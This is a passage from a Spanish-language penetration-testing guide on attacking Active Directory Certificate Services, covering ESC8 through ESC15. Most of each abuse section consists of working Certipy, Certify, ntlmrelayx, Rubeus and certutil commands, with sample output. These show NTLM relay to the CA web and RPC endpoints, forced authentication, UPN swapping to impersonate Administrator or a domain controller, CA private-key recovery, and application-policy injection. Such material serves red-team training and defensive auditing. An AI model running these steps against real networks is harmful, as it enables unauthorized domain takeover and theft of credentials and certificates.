                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Si la plantilla aún no define la extensión de directivas de emisión de certificados, el valor anterior se conserva después de la emisión.

3. **Emite la solicitud** (si tu rol también tiene permisos de aprobación de *Manage Certificates* ) o espera a que un operador la apruebe. Una vez emitido, descarga el certificado:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. El certificado resultante ahora contiene el OID malicioso de directiva de emisión y puede usarse en ataques posteriores (p. ej., ESC13, escalada de dominio, etc.).

> NOTA: El mismo ataque puede ejecutarse con Certipy ≥ 4.7 mediante el comando `ca` y el parámetro `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Retransmisión NTLM a los puntos de conexión HTTP de AD CS: ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Explicación

> [!TIP]
> En entornos donde **AD CS está instalado**, si existe un **punto de conexión de inscripción web vulnerable** y hay publicada al menos una **plantilla de certificado** que permita la **inscripción de equipos del dominio y la autenticación de cliente** (como la plantilla predeterminada **`Machine`** ), es posible que un atacante comprometa **cualquier equipo que tenga activo el servicio de cola de impresión**!

AD CS admite varios **métodos de inscripción basados en HTTP** , disponibles mediante roles de servidor adicionales que los administradores pueden instalar. Estas interfaces de inscripción de certificados basada en HTTP son susceptibles a los **ataques de retransmisión NTLM**. Un atacante, desde una **máquina comprometida, puede suplantar cualquier cuenta de AD que se autentique mediante NTLM entrante**. Mientras suplanta la cuenta de la víctima, un atacante puede acceder a estas interfaces web para **solicitar un certificado de autenticación de cliente usando las plantillas de certificado `User` o `Machine`**.

- La **interfaz de inscripción web** (una aplicación ASP antigua disponible en `http://<caserver>/certsrv/`), usa HTTP únicamente de forma predeterminada, lo que no ofrece protección contra los ataques de retransmisión NTLM. Además, permite explícitamente solo la autenticación NTLM a través de su encabezado HTTP Authorization, por lo que métodos de autenticación más seguros, como Kerberos, no son aplicables.
- El **Servicio de inscripción de certificados** (CES), el **Servicio web de directivas de inscripción de certificados** (CEP) y el **Servicio de inscripción de dispositivos de red** (NDES) admiten de forma predeterminada la autenticación Negotiate mediante su encabezado HTTP Authorization. La autenticación Negotiate **admite tanto** Kerberos como **NTLM**, lo que permite a un atacante **degradar a la autenticación NTLM** durante ataques de retransmisión. Aunque estos servicios web habilitan HTTPS de forma predeterminada, HTTPS por sí solo **no protege contra los ataques de retransmisión NTLM**. La protección contra los ataques de retransmisión NTLM en servicios HTTPS solo es posible cuando HTTPS se combina con la vinculación de canales. Lamentablemente, AD CS no activa la Protección extendida para la autenticación en IIS, necesaria para la vinculación de canales.<sup>[[6]](#references)</sup>

Un **problema** habitual de los ataques de retransmisión NTLM es la **breve duración de las sesiones NTLM** y la imposibilidad de que el atacante interactúe con servicios que **requieren la firma NTLM**.

Sin embargo, esta limitación se supera aprovechando un ataque de retransmisión NTLM para obtener un certificado para el usuario, ya que el periodo de validez del certificado determina la duración de la sesión, y el certificado puede usarse con servicios que **exigen la firma NTLM**. Para obtener instrucciones sobre cómo utilizar un certificado robado, consulta:


{{#ref}}
account-persistence.md
{{#endref}}

Otra limitación de los ataques de retransmisión NTLM es que **una cuenta víctima debe autenticarse en una máquina controlada por el atacante**. El atacante podría esperar o intentar **forzar** esta autenticación:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Abuso**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` enumera los **puntos de conexión HTTP de AD CS habilitados**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Las entidades de certificación (CA) empresariales usan la propiedad `msPKI-Enrollment-Servers` para almacenar los puntos de conexión del Servicio de inscripción de certificados (CES). Estos puntos de conexión se pueden analizar y enumerar con la herramienta **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Abuso con Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Abuso con [Certipy](https://github.com/ly4k/Certipy)

De forma predeterminada, Certipy solicita un certificado según la plantilla `Machine` o `User`, en función de si el nombre de la cuenta retransmitida termina en `$`. Para especificar una plantilla alternativa, se puede usar el parámetro `-template`.

A continuación, se puede emplear una técnica como [PetitPotam](https://github.com/ly4k/PetitPotam) para forzar la autenticación. Al tratar con controladores de dominio, es necesario especificar `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Sin extensión de seguridad - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Explicación

El valor **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) de **`msPKI-Enrollment-Flag`**, denominado ESC9, omite la extensión SID `szOID_NTDS_CA_SECURITY_EXT` de un certificado. Los ejemplos antiguos de ESC9 dependen del comportamiento de compatibilidad del KDC (`StrongCertificateBindingEnforcement=1`) o de una vía independiente de asignación débil de Schannel. El valor `1` es una **configuración histórica de compatibilidad**, no un valor predeterminado actual: Microsoft indica que la anulación del KDC dejó de ser compatible con la actualización de seguridad de Windows del 9 de septiembre de 2025. Comprueba las actualizaciones reales del objetivo y el punto de conexión de autenticación antes de aplicar una receta antigua.<sup>[[7]](#references)</sup> Consulta [la guía de implementación de Microsoft](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Entre las condiciones en las que la configuración de esta marca adquiere importancia se incluyen:

- En un KDC antiguo compatible, la directiva efectiva de vinculación de certificados permite la asignación; como alternativa, el punto de conexión de Schannel habilita por separado la asignación UPN mediante el bit `CertificateMappingMethods` de `0x4`.
- El certificado tiene marcada la opción `CT_FLAG_NO_SECURITY_EXTENSION` dentro de la configuración `msPKI-Enrollment-Flag`.
- El certificado especifica cualquier EKU de autenticación de cliente.
- Se dispone de permisos `GenericWrite` sobre alguna cuenta para comprometer otra.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Escenario de abuso

Supongamos que `John@corp.local` tiene permisos `GenericWrite` sobre `Jane@corp.local` y su objetivo es comprometer `Administrator@corp.local`. La plantilla de certificado `ESC9`, en la que `Jane@corp.local` tiene permiso para inscribirse, está configurada con la marca `CT_FLAG_NO_SECURITY_EXTENSION` en su opción `msPKI-Enrollment-Flag`.

Primero, se obtiene el hash de `Jane` mediante Shadow Credentials, gracias a los permisos `GenericWrite` de `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Después, se modifica el `userPrincipalName` de `Jane` a `Administrator`, omitiendo deliberadamente la parte del dominio `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Esta modificación no infringe las restricciones, dado que `Administrator@corp.local` sigue siendo distinto del `userPrincipalName` de `Administrator`.

A continuación, se solicita como `Jane` el certificado de la plantilla `ESC9`, marcada como vulnerable:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Cabe señalar que el `userPrincipalName` del certificado refleja el valor `Administrator`, sin ningún «SID del objeto».

A continuación, se restaura el `userPrincipalName` de `Jane` al valor original, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Al intentar autenticarse con el certificado emitido, se obtiene el hash NT de `Administrator@corp.local`. El comando debe incluir `-domain <domain>` porque el certificado no especifica el dominio:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Asignaciones débiles de certificados - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Explicación

A menudo se habla de dos directivas distintas de asignación de certificados en relación con ESC10. Comprueba la configuración en el punto de conexión que gestiona realmente la autenticación pertinente:

- `CertificateMappingMethods` de Schannel bajo `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` controla la asignación de certificados de cliente TLS en el servidor de aplicaciones. El bit UPN es `0x4`; en los sistemas actualizados, el valor predeterminado es `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` en `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` controlaba históricamente la compatibilidad de la vinculación de certificados de Kerberos. El valor `1` no es un valor predeterminado actual fiable, y Microsoft puso fin a la compatibilidad con esta anulación en la actualización de seguridad de Windows del 9 de septiembre de 2025. Su estado no describe por sí solo la asignación UPN de Schannel.<sup>[[7]](#references)</sup>

**Caso 1**

Históricamente, cuando un KDC antiguo respetaba `StrongCertificateBindingEnforcement=0`; compruebe el nivel de actualización, ya que esta anulación ya no es compatible con los sistemas actuales que tienen los parches instalados.

**Caso 2**

Cuando el punto de conexión del certificado de cliente de Schannel tiene habilitado el bit UPN de `CertificateMappingMethods` (`0x4`). Esta es una configuración independiente de la aplicación de la vinculación fuerte del KDC y sigue requiriendo un certificado de autenticación de cliente que se pueda inscribir, además de control efectivo sobre el atributo de la cuenta asignada.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Caso de abuso 1

En una implementación antigua en la que el KDC aún respeta `StrongCertificateBindingEnforcement=0`, el control de `userPrincipalName` de una cuenta puede formar parte de una vía de asignación débil a otra cuenta. La inscripción del certificado, la asignación, la identidad de destino y la autenticación correcta requeridas deben comprobarse por separado; una ACE `GenericWrite` o un valor del Registro por sí solos no demuestran que se haya tomado el control de una cuenta.

Por ejemplo, si tiene permisos `GenericWrite` sobre `Jane@corp.local`, un atacante intentará comprometer `Administrator@corp.local`. El procedimiento es similar al de ESC9 y permite utilizar cualquier plantilla de certificado.

Primero, se obtiene el hash de `Jane` mediante Shadow Credentials, aprovechando `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

A continuación, se cambia el `userPrincipalName` de `Jane` a `Administrator`, omitiendo deliberadamente la parte `@corp.local` para evitar una infracción de las restricciones.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Después, se solicita como `Jane` un certificado que permita la autenticación de cliente, utilizando la plantilla predeterminada `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

A continuación, se restablece el `userPrincipalName` de `Jane` a su valor original, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

La autenticación con el certificado obtenido devolverá el hash NT de `Administrator@corp.local`; el comando debe especificar el dominio porque el certificado no contiene información sobre este.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Caso de abuso 2

Con el bit de indicador `UPN` (`0x4`) incluido en `CertificateMappingMethods`, una cuenta A con permisos `GenericWrite` puede comprometer cualquier cuenta B que no tenga la propiedad `userPrincipalName`, incluidas las cuentas de equipo y la cuenta de administrador de dominio integrada `Administrator`.

En este caso, el objetivo es comprometer `DC$@corp.local`, empezando por obtener el hash de `Jane` mediante Shadow Credentials y aprovechando `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

A continuación, se establece el `userPrincipalName` de `Jane` en `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Se solicita un certificado para la autenticación de cliente como `Jane`, utilizando la plantilla predeterminada `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Una vez completado este proceso, se restablece el `userPrincipalName` de `Jane` a su valor original.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Para autenticarse mediante Schannel, se utiliza la opción `-ldap-shell` de Certipy; la autenticación se realiza correctamente como `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Desde el shell LDAP, comandos como `set_rbcd` permiten realizar ataques de delegación restringida basada en recursos (RBCD), que podrían comprometer el controlador de dominio.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Esta vulnerabilidad también afecta a cualquier cuenta de usuario que no tenga un `userPrincipalName` o cuyo valor no coincida con `sAMAccountName`. La cuenta predeterminada `Administrator@corp.local` es un objetivo prioritario debido a sus privilegios elevados de LDAP y a que, de forma predeterminada, no tiene un `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Retransmisión de NTLM a ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Explicación

Si el servidor de CA no está configurado con `IF_ENFORCEENCRYPTICERTREQUEST`, es posible realizar ataques de retransmisión de NTLM sin firma a través del servicio RPC. [Consulta la referencia aquí](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Puedes usar `certipy` para comprobar si la opción `Enforce Encryption for Requests` está deshabilitada; certipy mostrará las vulnerabilidades `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Escenario de abuso

Hay que configurar un servidor de retransmisión:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Nota: Para los controladores de dominio, debemos especificar `-template` en DomainController.

O usar la [versión bifurcada de impacket de sploutchy](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Acceso a una shell de la CA de ADCS con YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Explicación

Los administradores pueden configurar la autoridad de certificación para almacenar la clave en un dispositivo externo, como «Yubico YubiHSM2».

Si el dispositivo USB se conecta al servidor de CA mediante un puerto USB o, si el servidor de CA es una máquina virtual, mediante un servidor de dispositivos USB, se requiere una clave de autenticación (a veces denominada «contraseña») para que el proveedor de almacenamiento de claves genere y utilice claves en YubiHSM.

Esta clave o contraseña se almacena en el registro en `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` en texto sin cifrar.

Consulta la [referencia aquí](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Escenario de abuso

Si la clave privada de la CA está almacenada en un dispositivo USB físico cuando obtienes acceso a una shell, es posible recuperar la clave.

Primero, debes obtener el certificado de la CA (que es público) y luego:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Por último, usa el comando certutil `-sign` para falsificar un certificado arbitrario nuevo utilizando el certificado de la CA y su clave privada.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Abuso de vínculos de grupo OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Explicación

El atributo `msPKI-Certificate-Policy` permite agregar la política de emisión a la plantilla del certificado. Los objetos `msPKI-Enterprise-Oid`, responsables de emitir las políticas, se pueden encontrar en el contenedor OID de PKI del contexto de nomenclatura de configuración (CN=OID,CN=Public Key Services,CN=Services). Se puede vincular una política a un grupo de AD mediante el atributo `msDS-OIDToGroupLink` de este objeto, lo que permite que un sistema autorice a un usuario que presenta el certificado como si fuera miembro del grupo. [Consulta la referencia aquí](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

En otras palabras, cuando un usuario tiene permiso para inscribir un certificado y el certificado está vinculado a un grupo OID, el usuario puede heredar los privilegios de ese grupo.

Usa [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) para encontrar OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Escenario de abuso

Para encontrar un permiso de usuario, puedes usar `certipy find` o `Certify.exe find /showAllPermissions`.

Si `John` tiene permiso para inscribirse en `VulnerableTemplate`, el usuario puede heredar los privilegios del grupo `VulnerableGroup`.

Solo tiene que especificar la plantilla y obtendrá un certificado con los derechos de OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Abuso de la asignación explícita de certificados — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Explicación

La descripción en https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping es excepcionalmente detallada. A continuación se incluye una cita del texto original.<sup>[[14]](#references)</sup>

ESC14 aborda las vulnerabilidades derivadas de una «asignación explícita débil de certificados», principalmente por el uso indebido o la configuración insegura del atributo `altSecurityIdentities` en cuentas de usuario o equipo de Active Directory. Este atributo de varios valores permite a los administradores asociar manualmente certificados X.509 a una cuenta de AD con fines de autenticación. Cuando se rellenan, estas asignaciones explícitas pueden anular la lógica de asignación predeterminada de certificados, que suele basarse en los UPN o los nombres DNS del SAN del certificado, o en el SID integrado en la extensión de seguridad `szOID_NTDS_CA_SECURITY_EXT`.

Una asignación «débil» se produce cuando el valor de cadena usado en el atributo `altSecurityIdentities` para identificar un certificado es demasiado amplio, fácil de adivinar, depende de campos de certificado no exclusivos o usa componentes del certificado fáciles de falsificar. Si un atacante puede obtener o crear un certificado cuyos atributos coincidan con una asignación explícita débilmente definida para una cuenta privilegiada, puede usar ese certificado para autenticarse como esa cuenta e suplantarla.

Algunos ejemplos de cadenas de asignación potencialmente débiles de `altSecurityIdentities` son:

- Asignación únicamente por un nombre común (CN) compartido del sujeto: p. ej., `X509:<S>CN=SomeUser`. Un atacante podría obtener un certificado con este CN de una fuente menos segura.
- Uso de nombres distinguidos (DN) del emisor o del sujeto demasiado genéricos, sin especificaciones adicionales como un número de serie específico o un identificador de clave del sujeto: p. ej., `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Uso de otros patrones predecibles o identificadores no criptográficos que un atacante podría satisfacer en un certificado que pueda obtener legítimamente o falsificar (si ha comprometido una CA o ha encontrado una plantilla vulnerable, como en ESC1).

El atributo `altSecurityIdentities` admite varios formatos de asignación, como:

- `X509:<I>IssuerDN<S>SubjectDN` (asigna por el DN completo del emisor y del sujeto)
- `X509:<SKI>SubjectKeyIdentifier` (asigna por el valor de la extensión Subject Key Identifier del certificado)
- `X509:<SR>SerialNumberBackedByIssuerDN` (asigna por número de serie, calificado implícitamente por el DN del emisor); no es un formato estándar, normalmente es `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (asigna por un nombre RFC822, normalmente una dirección de correo electrónico, del SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (asigna por un hash SHA1 de la clave pública sin procesar del certificado; por lo general, es seguro)

La seguridad de estas asignaciones depende de los identificadores incluidos en ellas. Microsoft clasifica como **débiles** las asignaciones basadas en nombres de correo electrónico o de sujeto, incluida `X509:<RFC822>`. En el modo de cumplimiento total, se rechaza un certificado sin una asignación sólida; la actualización de seguridad de Windows de septiembre de 2025 eliminó la opción de volver al modo de compatibilidad. Por lo tanto, una asignación débil por sí sola no constituye actualmente una vía fiable de suplantación de identidad. Comprueba el nivel real de aplicación de parches del controlador de dominio y el comportamiento de asignación de certificados antes de evaluar un escenario de asignación débil. El acceso de escritura a `altSecurityIdentities` es una pista distinta: un atacante con un certificado de confianza adecuado podría añadir una asignación explícita **sólida** , sujeta a los permisos efectivos y a la validación del certificado. Consulta [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) y [la investigación sobre ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

También es necesario diagnosticar los errores de autenticación con certificados: una cuenta de destino deshabilitada o una contraseña caducada pueden impedir el inicio de sesión aunque el certificado siga siendo válido.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Escenario de abuso

ESC14 se dirige a las **asignaciones explícitas de certificados** en Active Directory (AD), concretamente al atributo `altSecurityIdentities`. Si este atributo está configurado (por diseño o por una configuración incorrecta), los atacantes pueden suplantar cuentas presentando certificados que coincidan con la asignación.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Escenario A: el atacante puede escribir en `altSecurityIdentities`

 **Requisito previo**: el atacante tiene permisos de escritura en el atributo `altSecurityIdentities` de la cuenta de destino, o permiso para concederlos mediante uno de los siguientes permisos sobre el objeto de AD de destino:  
- Propiedad de escritura `altSecurityIdentities`  
- Propiedad de escritura `Public-Information`  
- Propiedad de escritura (todas)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Propietario*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Escenario B: el destino tiene una asignación débil X509RFC822 (correo electrónico)

- **Requisito previo histórico/condicional**: el destino tiene una asignación X509RFC822 débil en `altSecurityIdentities`, el atacante puede editar el atributo `mail` de un solicitante de inscripción, y una plantilla adecuada incluye ese correo electrónico en un certificado de autenticación de cliente sin un SID vinculante en conflicto. La autenticación también requiere un entorno que siga aceptando la asignación débil; el modo de cumplimiento total rechaza las asignaciones de certificados que solo sean débiles. Un atributo `mail` editable por sí solo es solo una pista.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Escenario C: el destino tiene una asignación X509IssuerSubject

- **Requisito previo**: el destino tiene una asignación explícita X509IssuerSubject débil en `altSecurityIdentities`.El atacante puede establecer el atributo `cn` o `dNSHostName` de una entidad principal víctima para que coincida con el sujeto de la asignación X509IssuerSubject del destino. A continuación, el atacante puede inscribir un certificado como si fuera la víctima y usarlo para autenticarse como el destino.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Escenario D: el destino tiene una asignación X509SubjectOnly

- **Precondición**: El objetivo tiene una asignación explícita débil X509SubjectOnly en `altSecurityIdentities`. El atacante puede establecer el atributo `cn` o `dNSHostName` de una entidad principal víctima para que coincida con el asunto de la asignación X509SubjectOnly del objetivo. Entonces, el atacante puede inscribir un certificado como la víctima y usarlo para autenticarse como el objetivo.
### <span class="translation-source-anchor" id="concrete-operations"></span>operaciones concretas
#### <span class="translation-source-anchor" id="scenario-a"></span>Escenario A

Solicitar un certificado de la plantilla de certificado `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Guardar y convertir el certificado

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Autenticarse (con el certificado)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Limpiar (opcional)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Para conocer métodos de ataque más específicos en distintos escenarios, consulta lo siguiente: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Políticas de aplicación EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Explicación

La [investigación original sobre ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) explica cómo las políticas de aplicación incluidas en una solicitud para una plantilla V1 pueden anular el uso extendido de clave configurado en una **CA emisora sin parchear**.<sup>[[15]](#references)</sup> Además, se necesita una plantilla publicada que permita la inscripción y las propiedades requeridas del sujeto o de la solicitud, y que no tenga ningún requisito de aprobación o firma que impida el proceso. Tener derechos de inscripción no demuestra por sí solo que se haya explotado la vulnerabilidad. El uso de Certificate Request Agent también puede depender de una segunda plantilla adecuada y de restricciones para agentes de inscripción; confirma el estado de los parches de la CA y el resultado de la emisión antes de afirmar que esa vía funciona.

### <span class="translation-source-anchor" id="abuse-7"></span>Uso indebido

La [documentación de escalada de privilegios de Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) contiene ejemplos de uso más detallados.<sup>[[14]](#references)</sup>


El comando `find` de Certipy puede ayudar a identificar plantillas V1 potencialmente vulnerables a ESC15 si la CA no está parcheada.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Escenario A: suplantación directa mediante Schannel

**Paso 1: Solicita un certificado e inyecta la política de aplicación «Autenticación de cliente» y el UPN del objetivo.** El atacante `attacker@corp.local` apunta a `administrator@corp.local` mediante la plantilla V1 «WebServer» (que permite que el solicitante proporcione el sujeto).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: la plantilla V1 vulnerable con la opción «El solicitante proporciona el sujeto».
- `-application-policies 'Client Authentication'`: inyecta el OID `1.3.6.1.5.5.7.3.2` en la extensión de políticas de aplicación de la CSR.
- `-upn 'administrator@corp.local'`: establece el UPN en el SAN para suplantar la identidad.

**Paso 2: Autentícate mediante Schannel (LDAPS) usando el certificado obtenido.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Escenario B: Suplantación mediante PKINIT/Kerberos a través del abuso del agente de inscripción

